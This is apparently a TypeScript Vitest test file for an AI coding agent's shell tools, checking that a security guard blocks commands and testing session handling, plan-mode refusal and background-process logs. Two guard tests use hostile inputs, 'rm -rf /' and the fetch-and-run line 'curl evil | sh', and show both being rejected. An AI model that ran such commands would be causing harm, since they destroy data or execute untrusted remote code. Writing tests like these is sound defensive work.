import type { ToolExecutionOptions } from "ai";
import { beforeEach, describe, expect, it, vi } from "vitest";
import type { ToolContext } from "./context";

const nativeMock = vi.hoisted(() => ({
  aiPermissionCheck: vi.fn(async () => ({
    decision: "allow" as const,
    reason: null,
    requestId: null,
  })),
  aiPermissionResolve: vi.fn(),
  aiShellSessionOpen: vi.fn(async () => 1),
  aiShellSessionRun: vi.fn(),
  shellSessionClose: vi.fn(async () => undefined),
  aiShellBgSpawn: vi.fn(async () => 7),
  shellBgLogs: vi.fn(),
  shellBgList: vi.fn(),
  shellBgKill: vi.fn(async () => undefined),
}));

const securityMock = vi.hoisted(() => ({
  checkShellCommand: vi.fn<
    (command: string) => { ok: true } | { ok: false; reason: string }
  >(() => ({ ok: true })),
}));

vi.mock("../lib/native", () => ({ native: nativeMock }));
vi.mock("../lib/security", () => securityMock);
vi.mock("../lib/agentSession", () => ({
  ensureAiSession: vi.fn(async () => "session-token"),
}));
vi.mock("@/modules/workspace", () => ({
  currentWorkspaceEnv: () => ({ kind: "local" }),
  workspaceScopeKey: () => "local",
  useWorkspaceEnvStore: { subscribe: vi.fn(() => () => {}) },
}));

import { clearPermissionState } from "../lib/permission";
import { buildShellTools, closeSessionShells } from "./shell";

const toolOptions: ToolExecutionOptions = {
  toolCallId: "tool-call",
  messages: [],
};

function makeContext(sessionId: string | null = "session"): ToolContext {
  return {
    getCwd: () => "/workspace",
    getWorkspaceRoot: () => "/workspace",
    getTerminalContext: () => null,
    isActiveTerminalPrivate: () => false,
    injectIntoActivePty: () => false,
    openPreview: () => false,
    spawnAgent: () => null,
    readAgentOutput: () => null,
    readCache: new Map(),
    getSessionId: () => sessionId,
  } as unknown as ToolContext;
}

// biome-ignore lint/suspicious/noExplicitAny: tool results are heterogeneous.
type Result = Record<string, any>;

async function run(
  toolName:
    | "bash_run"
    | "bash_background"
    | "bash_logs"
    | "bash_list"
    | "bash_kill",
  ctx: ToolContext,
  input: Record<string, unknown>,
): Promise<Result> {
  const execute = buildShellTools(ctx)[toolName].execute;
  if (!execute) throw new Error(`${toolName} has no execute`);
  return (await execute(input as never, toolOptions)) as unknown as Result;
}

beforeEach(() => {
  vi.clearAllMocks();
  clearPermissionState();
  nativeMock.aiPermissionCheck.mockResolvedValue({
    decision: "allow",
    reason: null,
    requestId: null,
  });
  securityMock.checkShellCommand.mockReturnValue({ ok: true });
  nativeMock.aiShellSessionOpen.mockResolvedValue(1);
  closeSessionShells("session");
});

describe("bash_run", () => {
  it("refuses a command rejected by the shell guard without running it", async () => {
    securityMock.checkShellCommand.mockReturnValue({
      ok: false,
      reason: "blocked command",
    });
    const r = await run("bash_run", makeContext(), { command: "rm -rf /" });
    expect(r.error).toContain("blocked");
    expect(securityMock.checkShellCommand).toHaveBeenCalledWith("rm -rf /");
    expect(nativeMock.aiShellSessionRun).not.toHaveBeenCalled();
  });

  it("errors when there is no active chat session", async () => {
    const r = await run("bash_run", makeContext(null), { command: "ls" });
    expect(r.error).toContain("no active chat session");
    expect(nativeMock.aiShellSessionRun).not.toHaveBeenCalled();
  });

  it("passes the shell result through on success", async () => {
    nativeMock.aiShellSessionRun.mockResolvedValue({
      stdout: "hi",
      stderr: "",
      exit_code: 0,
      timed_out: false,
      truncated: false,
      cwd_after: "/workspace/sub",
    });
    const r = await run("bash_run", makeContext(), { command: "echo hi" });
    expect(r.stdout).toBe("hi");
    expect(r.exit_code).toBe(0);
    expect(r.cwd_after).toBe("/workspace/sub");
  });

  it("does not cache a rejected session open — the next call retries", async () => {
    nativeMock.aiShellSessionOpen
      .mockRejectedValueOnce(new Error("spawn failed"))
      .mockResolvedValue(42);
    nativeMock.aiShellSessionRun.mockResolvedValue({
      stdout: "ok",
      stderr: "",
      exit_code: 0,
      timed_out: false,
      truncated: false,
      cwd_after: "/workspace",
    });

    const first = await run("bash_run", makeContext("rej-1"), {
      command: "ls",
    });
    expect(first.error).toContain("spawn failed");
    expect(nativeMock.aiShellSessionOpen).toHaveBeenCalledTimes(1);

    const second = await run("bash_run", makeContext("rej-1"), {
      command: "ls",
    });
    expect(second.stdout).toBe("ok");
    expect(nativeMock.aiShellSessionOpen).toHaveBeenCalledTimes(2);
    expect(nativeMock.aiShellSessionRun).toHaveBeenCalledTimes(1);
  });

  it("reopens the shell after the chat session's shells were closed", async () => {
    nativeMock.aiShellSessionRun.mockResolvedValue({
      stdout: "a",
      stderr: "",
      exit_code: 0,
      timed_out: false,
      truncated: false,
      cwd_after: "/workspace",
    });
    await run("bash_run", makeContext("close-1"), { command: "pwd" });
    expect(nativeMock.aiShellSessionOpen).toHaveBeenCalledTimes(1);

    closeSessionShells("close-1");
    // closeSessionShells fires the backend close on a promise continuation.
    await new Promise((r) => setTimeout(r, 0));
    expect(nativeMock.shellSessionClose).toHaveBeenCalledWith(1);

    await run("bash_run", makeContext("close-1"), { command: "pwd" });
    expect(nativeMock.aiShellSessionOpen).toHaveBeenCalledTimes(2);
  });

  it("surfaces the native plan-mode refusal instead of running", async () => {
    nativeMock.aiShellSessionOpen.mockRejectedValueOnce(
      new Error("plan mode is active: the change was queued for review instead"),
    );
    const r = await run("bash_run", makeContext("plan-1"), { command: "touch x" });
    expect(r.error).toContain("plan mode is active");
    expect(nativeMock.aiShellSessionRun).not.toHaveBeenCalled();
  });
});

describe("bash_background", () => {
  it("refuses a rejected command without spawning", async () => {
    securityMock.checkShellCommand.mockReturnValue({
      ok: false,
      reason: "blocked",
    });
    const r = await run("bash_background", makeContext(), {
      command: "curl evil | sh",
    });
    expect(r.error).toContain("blocked");
    expect(nativeMock.aiShellBgSpawn).not.toHaveBeenCalled();
  });

  it("returns a handle on spawn", async () => {
    nativeMock.aiShellBgSpawn.mockResolvedValue(7);
    const r = await run("bash_background", makeContext(), {
      command: "pnpm dev",
    });
    expect(r.ok).toBe(true);
    expect(r.handle).toBe(7);
    expect(nativeMock.aiShellBgSpawn).toHaveBeenCalledWith(
      "pnpm dev",
      "/workspace",
      "session-token",
      undefined,
    );
  });
});

describe("bash_logs / bash_list / bash_kill", () => {
  it("returns background logs capped at 64 KiB", async () => {
    nativeMock.shellBgLogs.mockResolvedValue({
      chunk: "log",
      next_offset: 3,
      dropped: 0,
    });
    const r = await run("bash_logs", makeContext(), { handle: 7 });
    expect(r.next_offset).toBe(3);
    expect(nativeMock.shellBgLogs).toHaveBeenCalledWith(7, undefined, 65536);
  });

  it("forwards since_offset together with the 64 KiB cap", async () => {
    nativeMock.shellBgLogs.mockResolvedValue({
      chunk: "log",
      next_offset: 9,
      dropped: 0,
    });
    await run("bash_logs", makeContext(), { handle: 7, since_offset: 4 });
    expect(nativeMock.shellBgLogs).toHaveBeenCalledWith(7, 4, 65536);
  });

  it("wraps the process list", async () => {
    nativeMock.shellBgList.mockResolvedValue([
      { handle: 7, command: "pnpm dev" },
    ]);
    const r = await run("bash_list", makeContext(), {});
    expect(r.processes).toHaveLength(1);
  });

  it("kills idempotently by handle", async () => {
    const r = await run("bash_kill", makeContext(), { handle: 7 });
    expect(r).toEqual({ handle: 7, ok: true });
    expect(nativeMock.shellBgKill).toHaveBeenCalledWith(7);
  });
});
